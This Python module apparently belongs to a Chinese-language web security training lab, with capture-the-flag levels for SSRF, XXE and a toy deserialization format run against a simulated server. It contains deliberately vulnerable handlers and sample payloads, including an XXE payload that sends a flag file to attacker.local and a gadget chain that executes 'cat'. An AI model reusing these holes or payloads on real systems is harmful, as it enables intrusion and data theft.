"""服务端替我发请求：SSRF（3）· XXE（3）· 反序列化（3）"""

from __future__ import annotations

import base64
import re
from urllib.parse import urlparse

from . import sim
from .core import LEVELS, Resp, card, form, h, level, pre, route


# ==================================================================== SSRF


def _fetch_and_show(url, flag, extra=""):
    status, headers, body = sim.net_fetch(url)
    out = pre(f"GET {url}\nHTTP {status}\n\n{body}")
    return out + extra, flag in body


@level(
    "SSRF",
    "ssrf-1",
    "SSRF · 直接可控 URL",
    "图片抓取功能：填一个地址，服务端替你去下载并返回内容。",
    "读到内网 intranet.local/admin 里的 flag。",
    "参数就是目标地址。内网域名直接写进去——你打不到，但服务器打得到。",
)
def ssrf1(req):
    flag = LEVELS["ssrf-1"].flag
    sim.HOSTS["intranet.local"]["/admin"] = (200, {}, f"内网管理台 · 订单总数 1,204\nFLAG: {flag}")
    url = req.f("url") or req.q("url")
    out, won = "", False
    if url:
        out, won = _fetch_and_show(url, flag)
    body = card("图片抓取", form("/lab/ssrf-1", [("图片地址", "url", "http://intranet.local/admin")], submit="抓取"))
    return {"body": body, "out": out, "won": won}


@level(
    "SSRF",
    "ssrf-2",
    "SSRF · 字符串黑名单",
    "同一个抓取功能，这次服务端拒绝包含 127.0.0.1 或 localhost 的地址。",
    "访问 http://127.0.0.1/flag。",
    "IP 有很多种写法。127.1、0.0.0.0、十进制 2130706433 都会解析到本机。",
)
def ssrf2(req):
    flag = LEVELS["ssrf-2"].flag
    sim.HOSTS["127.0.0.1"]["/flag"] = (200, {}, f"本机调试服务\nFLAG: {flag}")
    url = req.f("url") or req.q("url")
    out, won = "", False
    if url:
        if "127.0.0.1" in url or "localhost" in url:
            out = pre(f"拒绝：地址里包含敏感字符串\n\n{url}")
        else:
            out, won = _fetch_and_show(url, flag)
    body = card("图片抓取（黑名单）", form("/lab/ssrf-2", [("图片地址", "url", "http://127.1/flag")], submit="抓取"))
    return {"body": body, "out": out, "won": won}


@level(
    "SSRF",
    "ssrf-3",
    "SSRF · 白名单 + 跳转",
    "只允许访问 *.seclab.local 的域名。share.seclab.local 上有个跳转接口。",
    "借跳转读到 intranet.local/admin 的 flag。",
    "白名单只校验第一跳。让白名单内的地址 302 到内网。",
)
def ssrf3(req):
    flag = LEVELS["ssrf-3"].flag
    sim.HOSTS["intranet.local"]["/admin"] = (200, {}, f"内网管理台\nFLAG: {flag}")
    url = req.f("url") or req.q("url")
    out, won = "", False
    if url:
        host = sim.normalize_host(urlparse(url).hostname or "")
        if not host.endswith("seclab.local"):
            out = pre(f"拒绝：只允许 *.seclab.local（host={host}）")
        else:
            out, won = _fetch_and_show(url, flag)
    body = card("图片抓取（白名单）", form("/lab/ssrf-3", [("图片地址", "url", "http://share.seclab.local/redirect")], submit="抓取"))
    return {"body": body, "out": out, "won": won}


# ==================================================================== XXE


@level(
    "XXE",
    "xxe-1",
    "XXE · 读取本地文件",
    "发票接口接收 XML，解析器开启了外部实体，并把解析后的字段回显。",
    "读取 /flag-xxe-1.txt。",
    "在 DOCTYPE 里定义实体，SYSTEM 指向 file://，然后在正文里引用它。",
)
def xxe1(req):
    flag = LEVELS["xxe-1"].flag
    sim.fs_write("/flag-xxe-1.txt", flag)
    xml = req.f("xml") or ""
    out = ""
    won = False
    if xml:
        parsed = sim.parse_xml(xml, allow_external=True)
        out = pre(f"解析结果：\n{parsed}")
        won = flag in parsed
    body = card(
        "发票接口",
        form("/lab/xxe-1", [("XML", "xml", '<invoice><buyer>林小雨</buyer><amount>199</amount></invoice>', "textarea")], submit="提交"),
    )
    return {"body": body, "out": out, "won": won}


@level(
    "XXE",
    "xxe-2",
    "XXE · 无回显（带外）",
    "同一个接口，这次不回显解析结果，只返回“已受理”。但服务端允许外部实体发起请求。",
    "通过带外请求把 flag 送到 attacker.local 的访问日志里。",
    "先定义参数实体读文件，再定义第二个实体，把 %f; 拼进 URL，最后引用它。",
)
def xxe2(req):
    flag = LEVELS["xxe-2"].flag
    sim.fs_write("/flag-xxe-2.txt", flag)
    xml = req.f("xml") or ""
    out = ""
    won = False
    if xml:
        sim.parse_xml(xml, allow_external=True)
        hits = [x for x in sim.STATE_LOG if "attacker.local" in x]
        out = pre("已受理。\n\nattacker.local 收到的请求：\n" + ("\n".join(hits) if hits else "（还没有）"))
        won = any(flag in x for x in hits)
    body = card(
        "发票接口（无回显）",
        form(
            "/lab/xxe-2",
            [
                (
                    "XML",
                    "xml",
                    '<?xml version="1.0"?>\n<!DOCTYPE r [\n <!ENTITY % f SYSTEM "file:///flag-xxe-2.txt">\n <!ENTITY send SYSTEM "http://attacker.local/?d=%f;">\n]>\n<r>&send;</r>',
                    "textarea",
                )
            ],
            submit="提交",
        ),
    )
    body += card("attacker.local 日志", '<p class="muted"><a href="/xxe/attacker-log">点这里查看</a></p>')
    return {"body": body, "out": out, "won": won}


route("GET", r"/xxe/attacker-log", lambda req: _attacker_log(req))


def _attacker_log(req):
    lines = "\n".join(sim.STATE_LOG) or "（空）"
    return Resp(200, card("attacker.local access.log", pre(lines)))


@level(
    "XXE",
    "xxe-3",
    "XXE · 藏在 SVG 里",
    "头像支持上传 SVG，服务端会用 XML 解析器读取 SVG 的尺寸与描述。",
    "在 SVG 里塞外部实体，读出 /flag-xxe-3.txt。",
    "SVG 就是 XML。把 DOCTYPE 写在 <svg> 前面，实体引用写进 <desc>。",
)
def xxe3(req):
    flag = LEVELS["xxe-3"].flag
    sim.fs_write("/flag-xxe-3.txt", flag)
    svg = req.f("svg") or ""
    out = ""
    won = False
    if svg:
        parsed = sim.parse_xml(svg, allow_external=True)
        out = pre(f"头像元数据：\n{parsed}")
        won = flag in parsed
    body = card(
        "头像上传（SVG）",
        form(
            "/lab/xxe-3",
            [
                (
                    "SVG",
                    "svg",
                    '<?xml version="1.0"?>\n<svg width="96" height="96"><desc>夏日</desc></svg>',
                    "textarea",
                )
            ],
            submit="上传",
        ),
    )
    return {"body": body, "out": out, "won": won}


# ==================================================================== 反序列化


class Toy:
    def __init__(self, cls, fields):
        self.cls = cls
        self.fields = fields

    def get(self, key, default=""):
        return self.fields.get(key, default)

    def __str__(self):
        return f"{self.cls}({', '.join(f'{k}={v}' for k, v in self.fields.items())})"


def serialize(cls, **fields):
    return "OBJ|" + cls + "|" + ";".join(f"{k}={v}" for k, v in fields.items())


def unserialize(text: str):
    """OBJ|Class|k=v;k=v，值里可以再嵌一个 OBJ|..."""
    text = text.strip()
    if not text.startswith("OBJ|"):
        raise ValueError("格式错误：应以 OBJ| 开头")
    parts = text.split("|", 2)
    cls = parts[1]
    body = parts[2] if len(parts) > 2 else ""
    fields = {}
    for kv in body.split(";"):
        if "=" not in kv:
            continue
        k, v = kv.split("=", 1)
        val = v.strip()
        fields[k.strip()] = unserialize(val) if val.startswith("OBJ|") else val
    return Toy(cls, fields)


def _trigger(obj, out, flags):
    """模拟魔术方法：对象被还原/销毁时触发的副作用。"""
    if obj.cls == "User":
        if obj.get("role") == "admin":
            flags.add("admin")
            out.append(f"欢迎，管理员 {obj.get('name', '')}。FLAG: <待发>")
    elif obj.cls == "Logger":
        cmd = obj.get("cmd")
        out.append(f"Logger 析构，执行：{cmd}")
        out.append(sim.shell(cmd))
    elif obj.cls == "Cache":
        inner = obj.get("data")
        if isinstance(inner, Toy):
            _trigger(inner, out, flags)
        else:
            out.append(f"Cache 缓存键：{inner}")


@level(
    "DES",
    "des-1",
    "反序列化 · 直接改属性",
    "登录态是把对象序列化后放进 Cookie 的：OBJ|User|name=lin.xiaoyu;role=member。"
    "服务端反序列化后直接信任 role。",
    "把 role 改成 admin。",
    "格式是 OBJ|类名|k=v;k=v。直接改字段，重新提交。",
)
def des1(req):
    flag = LEVELS["des-1"].flag
    blob = req.f("blob") or serialize("User", name="lin.xiaoyu", role="member")
    out = []
    won = False
    if req.f("blob"):
        try:
            obj = unserialize(blob)
            flags = set()
            _trigger(obj, out, flags)
            out.append(f"反序列化结果：{obj}")
            if "admin" in flags:
                won = True
                out.append(f"FLAG: {flag}")
        except ValueError as e:
            out.append(f"错误：{e}")
    body = card("登录态", form("/lab/des-1", [("序列化串", "blob", "OBJ|User|name=lin.xiaoyu;role=member")], submit="还原"))
    return {"body": body, "out": pre("\n".join(out)), "won": won}


@level(
    "DES",
    "des-2",
    "反序列化 · 藏在 Cookie 里",
    "这次序列化串被 base64 编码后放进了 Cookie。服务端解码后直接反序列化。",
    "解出结构，把 role 改成 admin，再编码回去。",
    "base64 不是加密。解出来是明文结构，改完再编码。",
)
def des2(req):
    flag = LEVELS["des-2"].flag
    raw = "OBJ|User|name=lin.xiaoyu;role=member"
    default_blob = base64.b64encode(raw.encode()).decode()
    blob = req.f("blob") or default_blob
    out = [f"当前 Cookie：{blob}", f"解码后：{raw}"]
    won = False
    if req.f("blob"):
        try:
            decoded = base64.b64decode(blob.encode()).decode()
            obj = unserialize(decoded)
            parts = []
            flags = set()
            _trigger(obj, parts, flags)
            out += parts + [f"反序列化结果：{obj}"]
            if "admin" in flags:
                won = True
                out.append(f"FLAG: {flag}")
        except Exception as e:
            out.append(f"错误：{e}")
    body = card("Cookie 登录态", form("/lab/des-2", [("Cookie 值", "blob", default_blob)], submit="还原"))
    return {"body": body, "out": pre("\n".join(out)), "won": won}


@level(
    "DES",
    "des-3",
    "反序列化 · 构造 gadget 链",
    "应用里有两个类：Cache（有 data 字段，析构时处理它）和 Logger（析构时会执行 cmd）。"
    "序列化格式支持值里嵌套另一个对象。",
    "构造一条链，让 Logger 执行 cat /flag-des-3.txt。",
    "把 Logger 塞进 Cache.data。值本身也是 OBJ|...，注意分号只在外层分隔字段。",
)
def des3(req):
    flag = LEVELS["des-3"].flag
    sim.fs_write("/flag-des-3.txt", flag)
    blob = req.f("blob") or ""
    out = []
    won = False
    if blob:
        try:
            obj = unserialize(blob)
            flags = set()
            _trigger(obj, out, flags)
            if any(flag in x for x in out):
                won = True
            else:
                out.append(f"（没有拿到 flag。当前对象：{obj}）")
        except ValueError as e:
            out.append(f"错误：{e}")
    body = card(
        "缓存服务",
        form(
            "/lab/des-3",
            [("序列化串", "blob", "OBJ|Cache|data=OBJ|Logger|cmd=cat /flag-des-3.txt")],
            submit="还原",
        ),
    )
    body += card("已知的两个类", pre("Cache:  data 字段，析构时处理 data\nLogger: cmd 字段，析构时执行 cmd"))
    return {"body": body, "out": pre("\n".join(out)), "won": won}
